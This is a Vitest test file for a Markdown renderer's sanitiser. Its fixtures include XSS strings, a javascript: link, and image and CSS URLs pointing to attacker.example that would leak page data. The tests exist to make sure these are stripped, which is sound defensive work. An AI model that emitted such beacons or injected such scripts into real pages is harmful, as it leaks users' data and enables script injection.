// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { renderMarkdown } from '../lib/markdown';

function render(md: string): HTMLElement {
  const div = document.createElement('div');
  div.innerHTML = renderMarkdown(md);
  return div;
}

describe('renderMarkdown', () => {
  it('renders Markdown', () => {
    const el = render('Some **bold** text');
    expect(el.querySelector('strong')?.textContent).toBe('bold');
  });

  it('removes scripts and event handlers', () => {
    const el = render('<script>alert(1)</script><a href="#" onclick="alert(1)">x</a>');
    expect(el.querySelector('script')).toBeNull();
    expect(el.querySelector('a')?.getAttribute('onclick')).toBeNull();
  });

  it('removes javascript: links', () => {
    const el = render('[x](javascript:alert(1))');
    expect(el.querySelector('a')?.getAttribute('href') ?? '').not.toContain('javascript');
  });

  it('opens links in a new tab without opener or referrer', () => {
    const a = render('[site](https://example.com)').querySelector('a')!;
    expect(a.getAttribute('target')).toBe('_blank');
    expect(a.getAttribute('rel')).toBe('noopener noreferrer');
  });

  it('removes images, so a reply cannot load a URL that leaks page content', () => {
    const el = render('![x](https://attacker.example/?data=secret) <img src="https://attacker.example/a.png">');
    expect(el.querySelector('img')).toBeNull();
  });

  it('removes style attributes, which can load URLs through CSS', () => {
    const el = render('<p style="background:url(https://attacker.example/x)">t</p>');
    expect(el.querySelector('p')?.getAttribute('style')).toBeNull();
  });

  it('wraps code blocks with a copy button and escapes the code', () => {
    const el = render('```js\nconst a = "<b>";\n```');
    const block = el.querySelector('.code-block')!;
    expect(block.querySelector('button.copy-code')).not.toBeNull();
    expect(block.querySelector('pre code')?.textContent).toBe('const a = "<b>";');
    expect(block.querySelector('pre code b')).toBeNull();
  });
});
